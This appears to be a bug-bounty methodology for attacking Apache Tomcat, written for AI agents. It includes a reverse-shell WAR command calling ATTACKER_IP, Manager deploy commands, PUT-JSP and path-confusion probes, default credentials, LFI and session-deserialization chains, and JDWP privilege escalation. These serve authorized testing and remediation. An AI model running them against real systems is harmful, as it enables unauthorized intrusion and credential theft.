---
technology: "Apache Tomcat"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
family: web-platforms
evidence: "14 files (see ../internal coverage ledger)"
source: "mined from 14 evidence files; enriched 2026-12-02 against Apache Tomcat security announcements, NVD, and vendor advisories; supplement 1 2026-12-15: default-webapp version oracles, ::$DATA PUT variant, CVE-2021-33037 smuggling row, mod_jk double-decode ancestry, KEV triage flags, nuclei template — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "mined from 14 evidence files + upstream-verified 2026-11-12: Apache Tomcat 9 Manager App How-To (role matrix, manager disabled by default, text-interface commands), NVD + JPCERT CVE-2017-12615/12617 (PUT JSP upload), NVD + oss-security + CSA-SG CVE-2020-9484 (session persistence deserialization, four prerequisites), NVD CVE-2019-0232 (Windows CGI args injection), Rapid7 + OffSec Metasploit Unleashed (auxiliary/scanner/http/tomcat_mgr_login defaults), github.com/mgeeky/tomcatWarDeployer (tool exists, JSP backdoor generator). AJP/Ghostcat gates: cross-referenced from this vault's ajp unit (verified there). Enrichment 2026-12-02 (version gates, mechanisms, and the current-year CVE table verified against primary sources): Apache Tomcat Manager How-To (roles, manager disabled by default, no stock users); lists.apache.org / oss-security announcements + NVD + Rapid7 ETR + CERT-EU 2025-014 + CSA-SG for CVE-2025-24813 (partial PUT RCE/info-disclosure chain, four conditions), CVE-2024-50379/56337 (JSP compilation TOCTOU, sun.io.useCanonCaches), CVE-2025-31650/31651, CVE-2025-48988/49125, CVE-2025-55752/55754, CVE-2025-61795; GitLab/Debian/Ubuntu trackers for affected/fixed ranges. Corrections: none to existing claims — additions only. SUPPLEMENT 1 2026-12-15: docs/examples default-webapp version oracles, CVE-2017-12615/12617 ::$DATA NTFS-stream PUT suffix variant, CVE-2021-33037 Transfer-Encoding request-smuggling row (NVD: 10.0.0-M1–10.0.6 / 9.0.0.M1–9.0.46 / 8.5.0–8.5.66, fixed 10.0.7 / 9.0.48 / 8.5.67; source's JSP-source-disclosure framing corrected against the record), CVE-2007-1860 mod_jk double-decoding as Route C ancestry (NVD: mod_jk 1.2.x < 1.2.23), CISA KEV flags for CVE-2017-12615 and CVE-2020-1938 (catalog verified), nuclei CVE-2017-12615 template — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only."
last-refresh: 2026-12-15
---

Companion page: [[tomcat|Apache Tomcat overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# Apache Tomcat Bug Bounty Methodology

**Scope:** Tomcat the container — Manager app, host-manager, WAR deployment, JSP execution, connector-adjacent CVEs — plus the config-file and JVM surfaces around it. **Out of scope:** AJP protocol internals (ajp unit), the Java deserialization gadget chains themselves (java-rmi/deserialization surfaces), products merely hosted on Tomcat (their own units).

**Authorization:** presume written permission. Default-credential brute on the Manager is noisy and lockout-prone; WAR deployment writes to disk and spawns a process — in production treat deploy as a demonstrated-but-not-executed step unless the program explicitly allows RCE proof. Every technique below is single-request or low-volume unless a flood is explicitly authorized and monitored. The state-changing actions — WAR deploy, PUT writes, partial-PUT session writes — are gated and called out where they appear.

## Where the money is (triage priority)

Tomcat's entire security model collapses to one question: *can you reach the Manager with a `manager-*` credential, or write a file the container will execute?* Everything else is a road to those two outcomes. Work this table top-down on a fresh target.

| Priority | Class | Typical Tomcat shape | Typical bounty severity |
|---|---|---|---|
| 1 | Manager RCE via WAR deploy | `/manager/html` or `/manager/text` reachable + a `manager-script`/`manager-gui` credential (default, leaked, or reused) | Critical |
| 2 | Proxy path-confusion to the Manager | nginx/Apache ACL fronts `/manager`; `/..;/` and `;matrix=params` reach it anyway | Critical (RCE if it leads to deploy) |
| 3 | Partial-PUT / PUT-JSP write-to-RCE | Default servlet `readonly=false`; CVE-2025-24813 (partial PUT) or CVE-2017-12617 (PUT JSP) | Critical |
| 4 | `tomcat-users.xml` / config-file credential disclosure | LFI, path traversal, git/backup leak, JMX user dump → plaintext passwords + role matrix | High–Critical (compounds with password reuse) |
| 5 | Session-persistence deserialization | FileStore PersistenceManager + a gadget library + a file-write primitive (CVE-2020-9484, revived by CVE-2025-24813) | Critical |
| 6 | Ghostcat (AJP file read) | 8009 exposed; pre-auth read of `WEB-INF/*` → config, source, more creds | High |
| 7 | CGI servlet argument injection | Windows + CGI servlet enabled + `enableCmdLineArguments` (CVE-2019-0232) | Critical (rare config) |
| 8 | JVM-side privesc post-foothold | `-agentlib:jdwp` debug agent, root-owned JVM, reused passwords in config | High (local → root) |
| 9 | Security-constraint / rewrite bypass | PreResources/PostResources mount (CVE-2025-49125), rewrite-rule bypass (CVE-2025-31651), path-confusion into other webapps | Medium–High |
| 10 | DoS (multipart, priority header, Range) | CVE-2025-48988 / 31650 / 61795 — demonstrate with one request, never a flood | Low–Medium (report-only) |
| 11 | Version/info disclosure | Banner on 404/`/manager/status`, CATALINA paths on the Debian landing page, verbose stack traces | Low–Info |

Priorities 1–5 are where the payouts live; 6–9 round out coverage; 10–11 are amplifiers and recon, not standalone crits. The decision tree below is this table expressed as a flow.

## Decision tree (one screen)

1. Banner/landing page confirms Tomcat + version → Phase 1.
2. `/manager` reachable + no creds → Phase 2 (cred acquisition: brute, file read, leaks, proxy bypass).
3. Manager creds or bypass → Phase 3 (WAR deploy = shell as tomcat user) → Phase 6 (loot/privesc).
4. Manager closed but version in a core-CVE window → Phase 4 (PUT JSP / partial-PUT / session deser / CGI / Ghostcat-via-8009).
5. Already on the box → Phase 5 (JVM flags, tomcat-users.xml, webapp deserialization).

## Phase 1 — Fingerprinting

**Precondition:** an in-scope host answering on an HTTP(S) port (default 8080, often proxied onto 80/443). **Goal:** confirm Tomcat, pin the exact version, and capture the two baseline responses (a 404 and the `/manager` 401) you will diff against later.

```bash
curl -s http://example.com:8080/does_not_exist   # 404 page carries "Apache Tomcat/9.0.31"
nmap -sC -sV example.com                         # "8080/tcp open http Apache Tomcat 10.1.19" / "Apache-Coyote/1.1"
```

Expected tells, in order of reliability: the stock 404/500 error page prints `Apache Tomcat/X.Y.Z` in its footer; the `Server:` header reads `Apache-Coyote/1.1` (older) or is stripped behind a proxy; `/manager/status` and `/host-manager` 401-challenge with a `WWW-Authenticate: Basic realm="Tomcat Manager Application"` header. Behind a reverse proxy the banner is usually gone — fall back to behavioral tells (the `;jsessionid=` URL-rewriting form, the exact 404 body shape, a 400 on a bare `OPTIONS *`).

Observed tells: the Debian landing page prints CATALINA_HOME (`/usr/share/tomcat9`) and CATALINA_BASE (`/var/lib/tomcat9`) plus the tomcat9-docs/examples/admin package list — free layout recon. `/manager/status` and 404 pages both carry the version. Changelog-hunt the exact version: read the fixes between it and the next release (9.0.31 → 9.0.35 deserialization fix note observed). nmap's `-sV` already versions it (9.0.38, 10.1.19, and 8.5.37 banners all observed).

**Decision point.** Map the pinned version to the changelog *before* firing any Phase 4 CVE — "running 9.0.31" is a hypothesis until the changelog maps the version to a fix. A banner that is suspiciously round (`9.0.0`) or a proxy that strips it entirely means you fingerprint by behavior and gate CVEs conservatively.

**Evidence to capture:** the raw 404 body with the version string; the `nmap -sV` line; the `/manager` 401 challenge headers. These three are your baseline and your version-gate proof.

## Phase 2 — Reaching the Manager (four observed routes)

**Precondition:** `/manager/html`, `/manager/text`, or `/host-manager` returns a 401 (reachable but credential-gated) rather than a 404 (not deployed) or a connection reset (firewalled). Stock Tomcat ships the Manager app with the roles defined but **no users assigned to them** — "access to the Manager application is completely disabled by default" (Tomcat Manager How-To). So a 401 means someone added a user; your job is to find that user's password or route around the check.

**Route A — default credentials.** Metasploit `auxiliary/scanner/http/tomcat_mgr_login` with its default wordlists (`tomcat_mgr_default_users/pass/userpass.txt`, TARGETURI `/manager/html`):

```text
[-] LOGIN FAILED: tomcat:admin (Incorrect)
[-] LOGIN FAILED: tomcat:tomcat (Incorrect)
[+] Login Successful: tomcat:s3cret      # (a classic default pair)
```

Try the role-relevant pairs first: `tomcat:tomcat`, `admin:admin`, `role1:role1`, `manager:manager`, `admin:s3cret`. Each failure is cheap; lockouts are the risk. **Scope discipline:** the Manager has no stock lockout, but a `LockOutRealm` (the default parent realm since Tomcat 7) locks an account after 5 failures in 5 minutes — so a wide brute *does* lock the legitimate account and announces you. Keep Route A to the ~10 classic pairs, single-threaded; if those miss, pivot to Routes B–D rather than escalating the wordlist.

**Route B — read `conf/tomcat-users.xml`.** Any LFI/file-read primitive: the 401 error page names the file, and on Debian the path is `/usr/share/tomcat9/etc/tomcat-users.xml` (upstream tarball installs keep it at `$CATALINA_BASE/conf/`). Observed variants: web LFI (`/news.php?file=../../../../usr/share/tomcat9/etc/tomcat-users.xml` — needed the `etc/` variant after a blank first guess), readable conf over a foothold (`conf/tomcat-users.xml` → admin/admin + a second password), ansible template `tomcat-users.xml.j2` (honest dead end there: passwords did not work and manager was not exposed; check anyway), distributed Docker/source package (the zip shipped a working plaintext password reused on SSH), post-shell `/opt/tomcat/conf/tomcat-users.xml`. The file also yields the **role matrix** (`manager-gui`, `manager-script`, `admin-gui`), telling you which interface to hit.

Expected content of the file — read it for both the password *and* the role:

```xml
<!-- VULNERABLE — plaintext password, manager-gui role, no scoping -->
<tomcat-users>
  <role rolename="manager-gui"/>
  <role rolename="manager-script"/>
  <user username="admin" password="Sup3rSecret!" roles="manager-gui,manager-script"/>
</tomcat-users>
```

A single `manager-script` or `manager-gui` line here is Phase 3. Note the password storage: stock Tomcat stores `tomcat-users.xml` passwords in **plaintext** unless a `CredentialHandler` (e.g. `MessageDigestCredentialHandler` with a salted digest) is configured on the Realm — so a readable file is almost always a readable password.

**Route C — proxy path-confusion when an ACL fronts the manager.** Tomcat normalizes `/..;/` and `;params`; nginx/Apache location blocks and mTLS checks match the raw path:

```text
http://example.com/anything/..;/manager/html        # 403'd direct, 200 via confusion (observed twice)
https://example.com/manager/test/..;/html/upload     # then deploy through the confused path (observed)
https://example.com/admin;foo=bar/dashboard          # matrix-param form; nginx sees ;..., tomcat strips it (observed)
```

The mechanism is a parser disagreement: the proxy's location block matches the literal request path, while Tomcat first strips `;jsessionid`-style path parameters (`;foo=bar`) and then resolves `/..;/` as a path segment that collapses to `/../`. So `/anything/..;/manager/html` is `403`-blocked at the proxy (path starts `/anything/`) and `200` at Tomcat (path resolves to `/manager/html`).

```nginx
# FRAGILE — proxy matches the raw path; Tomcat normalizes differently
location /manager/ { deny all; }          # /x/..;/manager/html sails straight past this

# ROBUST — normalize at the proxy, or never expose the manager through it
# merge_slashes on; and a positive allowlist, or bind the Manager to a
# separate internal connector the proxy cannot reach at all.
```

One observed variant traversed into another webapp: `/hosting/..;/examples/servlets/` reached the default examples app's SessionExample servlet — session-attribute tampering (set `s_IsLoggedInUserRoleManager=true`) without any manager creds at all. Also fuzz for the manager when it is unlinked (ffuf found `/manager` on an unlinked install, observed).

**Decision point.** When the direct path 403s, try the confusion forms *before* writing the endpoint off. Test them one request at a time and record the pair (blocked-direct vs. allowed-confused) — the proxy config *is* the vulnerability even if you deploy nothing.

**Route D — adjacent channels.** An exposed JMX/RMI port dumps configured Tomcat users (roles included) without touching HTTP (observed, via the java-rmi surface: `manager:<password>` with role list). Git repos and backups in scope may hold the manager password outright (observed — credentials in a repo's git log).

Role gates (upstream, Tomcat Manager How-To): `manager-gui` = HTML UI; `manager-script` = text API `/manager/text` + status; `manager-jmx` = JMX proxy + status ("effectively low-level root-like"); `manager-status` = status only; host-manager wants `admin-gui`/`admin-script`. A user without any `manager-*` role cannot deploy at all — check the matrix you leaked. Note the documented hardening the defenders *should* have applied and you should flag if absent: `manager-gui` and `manager-script`/`manager-jmx` are not meant to be combined on one user (a CSRF on a `manager-gui` session otherwise reaches the scripting interface).

**Evidence to capture for Phase 2:** the working credential (redacted in the report to its first/last char), the exact route (which curl/confusion pair worked), and the leaked role matrix. For Route C, capture the blocked and allowed raw request/response pair side by side.

## Phase 3 — WAR deployment (creds → shell)

**Precondition:** a credential with `manager-script` (for the curl/text workflow) or `manager-gui` (for the HTML upload form), confirmed against the leaked role matrix. **This is a state-changing, disk-writing, process-spawning action** — in a production bug bounty, deploy a benign marker WAR (a JSP that prints a fixed nonce), prove execution, and undeploy; reserve a reverse shell for programs that explicitly authorize RCE proof.

1. msfvenom payload: `msfvenom -p java/jsp_reverse_shell LHOST=ATTACKER_IP LPORT=4443 -f war -o shell.war` (or a hand-rolled JSP backdoor WAR). For a non-destructive PoC, a one-line JSP (`<%= "pwned-" + System.getProperty("user.name") %>`) packaged as a WAR proves code execution without a shell.
2. Deploy — GUI: `/manager/html` upload form. Text API:

```bash
curl -u tomcat:«manager-password» --upload-file shell.war \
  "http://example.com:8080/manager/text/deploy?path=/shell"
# -> OK - Deployed application at context path [/shell]
```

3. Trigger `http://example.com:8080/shell/` (or the JSP inside) → shell as the `tomcat` user. Undeploy after: `/manager/text/undeploy?path=/shell` (Metasploit's tomcat_mgr_upload does deploy→stage→undeploy automatically — observed output shows the undeploy trail).

```bash
curl -u tomcat:«manager-password» \
  "http://example.com:8080/manager/text/undeploy?path=/shell"
# -> OK - Undeployed application at context path [/shell]
```

Tools in prose: Metasploit `exploit/multi/http/tomcat_mgr_upload` (default `java/meterpreter/reverse_tcp`, TARGETURI `/manager`), `auxiliary/scanner/http/tomcat_mgr_login` for Route A, and tomcatWarDeployer (mgeeky) — generates and deploys a JSP backdoor WAR plus command interface given manager creds; all are equivalent to the curl workflow above.

**HTML-form path (manager-gui only).** The HTML upload form carries a CSRF nonce (Tomcat's `CsrfPreventionFilter`); you cannot replay the POST blind. Load `/manager/html` first, scrape the nonce, then post the WAR with it — Burp intercept is the usual way, and Metasploit handles it for you.

**Evidence to capture:** the `OK - Deployed` line, one request to the deployed context returning your nonce/`user.name`, and the `OK - Undeployed` line proving cleanup. Name the artifact, its context path, and the exact deploy time in the report.

## Phase 4 — Version-gated core CVEs (verify the gate before firing)

**Precondition:** the Manager is closed (or you want a pre-auth path), and Phase 1 pinned a version. Gate every claim below against the banner *and* the changelog before sending anything. Most of these require a non-default server configuration — the configuration itself is often the finding.

- **CVE-2025-24813 — partial PUT, the current headline (verify the gate).** Fixed in 11.0.3 / 10.1.35 / 9.0.99 (affected 11.0.0-M1–11.0.2, 10.1.0-M1–10.1.34, 9.0.0.M1–9.0.98; EOL 8.5.x also affected). CVSS 9.8, reported exploited in the wild. Two outcomes from one primitive, both needing the Default servlet writable (`readonly=false`, non-default) and partial PUT (**enabled by default**):
  - *Info disclosure / file corruption* needs only those two conditions — partial PUT buffers the body in a temp file whose name is derived from the request path (Tomcat replaces `/` with `.` in the generated name), letting you view or inject content into security-sensitive files.
  - *RCE* additionally needs Tomcat's **file-based session persistence** (`PersistenceManager` + `FileStore`, non-default) and a deserialization-gadget library on the classpath ("the case for many Java applications"). The partial-PUT temp file lets you plant a serialized session; a crafted `JSESSIONID` then forces Tomcat to deserialize it — the CVE-2020-9484 chain revived, now *without* needing to know the session filename or the sub-directory layout. Report the writable Default servlet as the root cause even if you stop at the info-disclosure variant.
- **CVE-2024-50379 / CVE-2024-56337 — JSP-compilation TOCTOU (case-insensitive FS only).** 56337 is the complete fix (50379's was incomplete); fixed with extra `sun.io.useCanonCaches` checks in 11.0.3 / 10.1.35 / 9.0.99 (affected through 11.0.1 / 10.1.33 / 9.0.97). A race during JSP compilation on a **case-insensitive filesystem** (Windows, macOS) with the Default servlet **write-enabled** → RCE. Same root config as CVE-2025-24813 (`readonly=false`); on Windows targets, test both. The defender's mitigation (and your tell that it is patched) is `-Dsun.io.useCanonCaches=false` plus the version floor.
- **CVE-2017-12615 / CVE-2017-12617 — PUT JSP upload** (readonly=false on the Default servlet). 12615: 7.0.0–7.0.79; 12617 (bypass of the 12615 patch): 9.0.0.M1–9.0.0, 8.5.0–8.5.22, 8.0.0.RC1–8.0.46, 7.0.0–7.0.81 (NVD/JPCERT; some bypass variants need Windows). Test: `PUT /shell.jsp/` (trailing slash/NUL/`%20` suffix variants) then GET it. Requires the admin to have set `readonly=false` — rare in the wild, instant shell when present. (The same `readonly=false` misconfiguration is the gate for CVE-2025-24813 and CVE-2024-56337 above — one config check covers all three eras.)

```bash
# single probe — upload then fetch; one request each, benign marker payload
curl -s -X PUT "http://example.com:8080/poc.jsp/" \
  --data-binary '<%= "put-jsp-" + System.getProperty("user.name") %>'
curl -s "http://example.com:8080/poc.jsp"     # -> put-jsp-tomcat  == RCE confirmed
```

```xml
<!-- VULNERABLE — conf/web.xml: Default servlet made writable -->
<servlet>
  <servlet-name>default</servlet-name>
  <servlet-class>org.apache.catalina.servlets.DefaultServlet</servlet-class>
  <init-param><param-name>readonly</param-name><param-value>false</param-value></init-param>
</servlet>

<!-- SECURE — readonly defaults to true; leave it, or set it explicitly -->
<init-param><param-name>readonly</param-name><param-value>true</param-value></init-param>
```

- **CVE-2020-9484 — session-persistence deserialization.** 10.0.0-M1–M4, 9.0.0.M1–9.0.34, 8.5.0–8.5.54, 7.0.0–7.0.103 (fixed 10.0.0-M5/9.0.35/8.5.55/7.0.104). Four prerequisites (NVD): PersistenceManager with FileStore; `sessionAttributeValueClassNameFilter="null"` (default without SecurityManager); attacker controls a file's contents *and* name on the server; attacker knows the relative path from the FileStore dir. Observed chain (9.0.27): upload file `f` via the app → set cookie `JSESSIONID=../../../../../../../opt/samples/uploads/f` (Tomcat appends `.session`) → CommonsCollections2 payload deserialized → shell as tomcat. CVE-2025-24813 is the modern revival that drops the last two prerequisites. Incomplete-fix follow-ups: CVE-2021-25329, TOCTOU CVE-2022-23181 (upstream changelog).

```xml
<!-- VULNERABLE — context.xml: file-based session persistence, no value filter -->
<Manager className="org.apache.catalina.session.PersistentManager">
  <Store className="org.apache.catalina.session.FileStore" directory="/opt/sessions"/>
</Manager>
<!-- SECURE — don't persist sessions to disk; or pin the allowed value classes -->
<Manager className="org.apache.catalina.session.PersistentManager"
         sessionAttributeValueClassNameFilter="java\.lang\.(?:Boolean|Integer|String)">
  <Store className="org.apache.catalina.session.FileStore" directory="/opt/sessions"/>
</Manager>
```

- **CVE-2019-0232 — CGI servlet args injection.** Windows only, 9.0.0.M1–9.0.17, 8.5.0–8.5.39, 7.0.0–7.0.93, with the CGI servlet (disabled by default) *and* `enableCmdLineArguments` enabled: query-string args reach `CreateProcess` via .bat/.cmd quoting rules → RCE. CGI being enabled at all is the finding; report it.

```xml
<!-- VULNERABLE — CGI servlet enabled with command-line arguments on Windows -->
<servlet>
  <servlet-name>cgi</servlet-name>
  <servlet-class>org.apache.catalina.servlets.CGIServlet</servlet-class>
  <init-param><param-name>enableCmdLineArguments</param-name><param-value>true</param-value></init-param>
</servlet>
<!-- SECURE — CGI servlet left disabled (default); if required, enableCmdLineArguments=false -->
```

- **Ghostcat (CVE-2020-1938)** — AJP-only; see the ajp unit in this vault for gates (≤9.0.30/8.5.50/7.0.99) and the file-read mechanics. On a Tomcat with 8009 open, Ghostcat is often the cheaper pre-auth path to `WEB-INF/web.xml` compared to everything above.

**Current-year lower-severity gates to recognize (not fire blindly):** CVE-2025-31651 (rewrite-rule bypass of security constraints — only with specific rewrite configs), CVE-2025-49125 (security-constraint bypass when PreResources/PostResources are mounted outside the webapp root), CVE-2025-55752 (rewrite normalize-before-decode traversal → RCE *only* when PUT is enabled). These are configuration-dependent; confirm the config (a leaked `rewrite.config`, a visible PreResources mount) before claiming them.

**Evidence to capture for Phase 4:** the version-gate proof (banner + changelog mapping), the single probe request/response showing the benign marker executing or the sensitive file leaking, and an explicit statement of which non-default config enabled it. Do not chain to a full shell in production unless authorized — the writable servlet or enabled CGI *is* the report.

## Phase 5 — Post-foothold on the box

**Precondition:** a shell or file-read as any user on the Tomcat host (from Phase 3, Phase 4, or an unrelated foothold). **Goal:** credentials to reuse and a path to root.

- **Read the JVM flags**: `ps aux | grep java`. `-agentlib:jdwp=transport=dt_socket,address=localhost:8000,server=y` on a root-owned Tomcat = JDWP attach via jdb (set a breakpoint in a servlet's `init()`, break → evaluate) → code exec as root (observed). Note you may be unable to read the config files as your user — the ps line still leaks paths and versions.

```bash
ps aux | grep -i catalina        # leaks CATALINA_BASE/HOME, -javaagent/-agentlib, -D flags, the run-as user
ss -lntp | grep -E '8000|8009'   # jdwp (8000) bound locally, AJP (8009) — both are escalation leads
```

- **`tomcat-users.xml` everywhere you land**: `/opt/tomcat/conf/`, `/usr/share/tomcat9/etc/`, `/var/lib/tomcat9/` — plus backups (`.j2` templates, `web.xml.bak` holding JSF ViewState config). Passwords inside are reused on SSH/users more often than they are used on the manager itself (observed repeatedly).
- **Webapp deserialization on the Tomcat you already trust**: JSF ViewState RCE once the encryption key leaks from `web.xml.bak`-style files (MyFaces viewstate forging, observed), SnakeYAML `!!javax.script.ScriptEngineManager` URL objects (observed), crafted `mysql.host`-style jdbc URLs (observed). Tomcat's jars make the gadget libraries reachable.
- **webapps/ directory review**: list `/usr/local/tomcat/webapps/` for deployed WARs and pull them for source review — jd-gui decompile of `*.class` inside a WAR exposes authz logic (observed: hidden `s_IsLoggedInUserRoleManager` parameter). Note Debian split: `CATALINA_BASE` webapps vs `/usr/share/tomcat9` docs (the Debian landing page tells you which layout).

**Evidence to capture:** the `ps` line verbatim for a JDWP/root finding; the config path and the reused credential for a password-reuse finding (and then demonstrate the reuse — SSH as the named user — before rating it critical).

## Phase 6 — Disclosure notes

- Version-gate every core CVE claim against the banner AND the changelog (the observed method: next-version fix text). "Running 9.0.31" alone is a hypothesis until the changelog maps it.
- Manager access via path-confusion: the *proxy config* is the vulnerability (ACL bypass), even if you deploy nothing; report the confusion pair with raw request/response evidence.
- Default creds are a config finding; the WAR deploy proves impact — state which artifact you deployed, where, and that you undeployed.
- `tomcat-users.xml` disclosure severity = the blast radius of the reused passwords, not the file itself; demonstrate the reuse (SSH as named user) before rating it critical.
- For a partial-PUT / PUT-JSP finding, report the *writable Default servlet* (`readonly=false`) as the root cause — it is one misconfiguration spanning CVE-2017-12617, CVE-2024-56337, and CVE-2025-24813, and fixing it closes all three.

### Report structure (impact-first)

1. **Title — impact first.** "Unauthenticated RCE on example.com via writable Default servlet (partial PUT, CVE-2025-24813)" beats "Tomcat misconfiguration".
2. **Preconditions.** The exact config that enabled it (`readonly=false`, exposed `/manager`, FileStore persistence), pinned version, and the role you needed.
3. **Steps / PoC.** Copy-pasteable `curl`, one request per step, expected vs. actual, benign marker payloads only.
4. **Evidence.** The version-gate proof, the single PoC request/response, the cleanup (undeploy) line. Never exfiltrate more than the proof needs; delete any artifact you deployed and any test account.
5. **Remediation.** Point at the config pattern — `readonly=true`, patch to the version floor, remove the Manager from the proxy surface, bind JDWP off the box, stop persisting sessions to disk.

Severity rules of thumb: Manager RCE / write-to-RCE — Critical; `tomcat-users.xml` disclosure with demonstrated reuse — High–Critical; proxy path-confusion reaching the Manager — High (Critical if it deploys); Ghostcat file read — High; CORS/host/rewrite-bypass without an authz consequence — Medium; DoS and version disclosure — Low/Info.

## Scope and noise discipline (what NOT to do at volume)

- **Do not wide-brute the Manager.** `LockOutRealm` (the default parent realm) locks an account after 5 failures / 5 minutes — a long wordlist locks the real admin and lights up the SOC for a config you could have confirmed with ten pairs. Keep Route A to the classic pairs, single-threaded.
- **Do not deploy a persistent shell in production.** A benign marker WAR that echoes `user.name`, then an undeploy, proves the same impact without leaving a backdoor someone else can find. Reserve reverse shells for programs that authorize them in writing.
- **Do not flood the DoS CVEs.** CVE-2025-48988 (multipart), CVE-2025-31650 (priority-header), CVE-2025-61795 (temp-file) and the Ghostcat-adjacent resource issues are demonstrable with *one* crafted request and an observed latency/memory delta. A sustained flood is an outage you are liable for — send one, measure, stop.
- **Do not PUT real webshells onto production.** The partial-PUT/PUT-JSP PoCs here write a fixed-nonce JSP and nothing executable-for-others; a world-readable `cmd.jsp` is a liability and a finding *against you*.
- **Do not pivot past the writable servlet / exposed manager in production** unless the chain to RCE is in scope — the misconfiguration is already the report, and the session-deser chain writes to disk.
- **Attribute carefully.** Behind a proxy, `request.client` may be the proxy's IP and your probes may share a rate-limit budget with real users; keep volume low so you do not degrade service for others.

## Verified CVE quick table (weighted to current-year)

Fixed-version floors below are the Apache-announced releases; EOL 8.5.x is affected by most of these with no fix (upgrade off it). Verify the banner-to-changelog mapping before firing. CVEs older than ~1 year are compressed to one line of context — the live techniques are the 2025 cluster.

| CVE | Component / condition | Problem (attacker view) | Fixed |
|---|---|---|---|
| CVE-2025-24813 | Default servlet `readonly=false` + partial PUT (default on); RCE also needs FileStore persistence + a gadget lib | Partial-PUT temp file (path `/`→`.`) → view/inject sensitive files; with session persistence, plant a serialized session + crafted `JSESSIONID` → deserialization RCE. CVSS 9.8, exploited in the wild | 9.0.99 / 10.1.35 / 11.0.3 |
| CVE-2024-56337 (and -50379) | Default servlet write-enabled on a **case-insensitive FS** (Windows/macOS) | TOCTOU during JSP compilation → RCE; 50379's fix was incomplete, 56337 adds `sun.io.useCanonCaches` checks | 9.0.99 / 10.1.35 / 11.0.3 (+ `-Dsun.io.useCanonCaches=false`) |
| CVE-2025-55752 | Rewrite rule manipulating the URI + **PUT enabled** | Rewritten URL normalized before decode → path traversal → RCE when PUT is on | 9.0.109 / 10.1.45 / 11.0.11 |
| CVE-2025-55754 | Logging on **Windows** consoles | Unescaped ANSI sequences in crafted URLs injected into logs → console/clipboard manipulation | 9.0.109 / 10.1.45 / 11.0.11 |
| CVE-2025-49125 | PreResources/PostResources mounted outside the webapp root | Security-constraint bypass reaches protected resources via the aliased mount | 9.0.106 / 10.1.42 / 11.0.8 |
| CVE-2025-48988 | Any multipart-accepting endpoint | Multipart part headers counted as parameters and held in memory → memory-exhaustion DoS | 9.0.106 / 10.1.42 / 11.0.8 |
| CVE-2025-31651 | Specific (uncommon) rewrite-rule configs | Crafted input bypasses rewrite-rule security constraints | 9.0.104 / 10.1.40 / 11.0.6 |
| CVE-2025-31650 | HTTP/2 priority handling | Invalid HTTP priority headers leak memory on failed requests → DoS | 9.0.104 / 10.1.40 / 11.0.6 |
| CVE-2025-61795 | Multipart uploads | Temporary copies of uploaded parts not cleaned up promptly → disk/resource DoS | 9.0.110 / 10.1.47 / 11.0.12 |
| CVE-2020-9484 | FileStore session persistence + file-write primitive + known path | Older session-deserialization RCE; superseded as a live technique by CVE-2025-24813 | 7.0.104 / 8.5.55 / 9.0.35 / 10.0.0-M5 |
| CVE-2020-1938 (Ghostcat) | AJP connector exposed (8009) | Pre-auth read of `WEB-INF/*`; see the ajp unit for gates/mechanics | 7.0.100 / 8.5.51 / 9.0.31 |
| CVE-2019-0232 | Windows + CGI servlet + `enableCmdLineArguments` | Query-string args reach `CreateProcess` → RCE | 7.0.94 / 8.5.40 / 9.0.19 |
| CVE-2017-12617 | Default servlet `readonly=false` | PUT a `.jsp` (suffix tricks bypass the 12615 patch) → RCE | 7.0.82 / 8.0.47 / 8.5.23 / 9.0.1 |

**Verify before you report.** Severity ratings for the 2025 cluster diverge wildly between sources (one tracker rated CVE-2025-55754 as 9.6 critical, another as 6.5; CVE-2025-31651 is "low, unlikely configs" per Apache but "critical" on some trackers). Gate on the **Apache announcement / GHSA**, not on a vendor blog or an aggregator's inflated CVSS. And a target-side Tomcat-*core* unauthenticated RCE is an extraordinary claim — demand the Apache advisory link before accepting one from a secondary source; most "Tomcat RCE" is really a non-default config (writable servlet, enabled CGI) you must confirm on the target.

## Coverage closeout — falsifiable claims

Know when you are done. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the payload, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The Manager is reachable and accepts a credential | `/manager/*` 404s or is bound off the public connector; the classic default pairs fail; no leaked/reused password works (Phase 2) |
| A fronting proxy's ACL can be path-confused to the Manager | `/x/..;/manager/html` and `;foo=bar` matrix forms return the same 403 as the direct path (Route C) |
| The Default servlet will accept a written file | `PUT /poc.jsp/` returns 403/405 and no file appears (`readonly` is true); partial PUT writes nothing retrievable (Phase 4) |
| A file-read primitive reaches `tomcat-users.xml` | every traversal/LFI variant for `conf/` and the Debian `etc/` path is blocked or the file holds no usable credential (Route B) |
| Session state is deserialized from a path I influence | FileStore persistence is not configured, or `sessionAttributeValueClassNameFilter` pins safe classes, or no gadget lib is reachable (CVE-2020-9484 / -2025-24813) |
| The AJP connector exposes `WEB-INF` pre-auth | 8009 is closed/firewalled or the version is past the Ghostcat floor (ajp unit) |
| The running version matches a fired CVE's window | the banner-to-changelog mapping lands past the fix floor for every CVE in the quick table |
| A post-foothold credential is reused elsewhere | the plaintext password from config authenticates to nothing else (SSH, other panels) |

The one claim you can rarely close from outside: whether session persistence / a gadget library is present for the CVE-2025-24813 RCE variant — name it as a residual risk gated on the target's internal config, and report the writable servlet (the part you *can* prove) as the finding.

## Appendix A — Tool mapping (prose)

- **nmap** (`-sC -sV`) — banner/version, favicon, service detection; the entry point for Phase 1.
- **curl** — 401 page recon, `/manager/text` deploy/undeploy API, PUT-JSP and partial-PUT PoCs, path-confusion probes.
- **Metasploit** — `auxiliary/scanner/http/tomcat_mgr_login` (default-cred brute, built-in tomcat wordlists), `exploit/multi/http/tomcat_mgr_upload` (WAR deploy, java/meterpreter payloads).
- **tomcatWarDeployer** (mgeeky) — standalone WAR backdoor generator/deployer; alternative when Metasploit is off-menu.
- **msfvenom** — `java/jsp_reverse_shell` `-f war` payload packaging (also plain JSP by hand; a fixed-nonce JSP for non-destructive PoC).
- **ffuf/gobuster** — manager/host-manager discovery when unlinked (observed).
- **jd-gui / jadx-class based decompilers** — WAR/class decompilation for webapp authz review (observed).
- **jdb** — JDWP attach against a debug-enabled Tomcat JVM (observed).
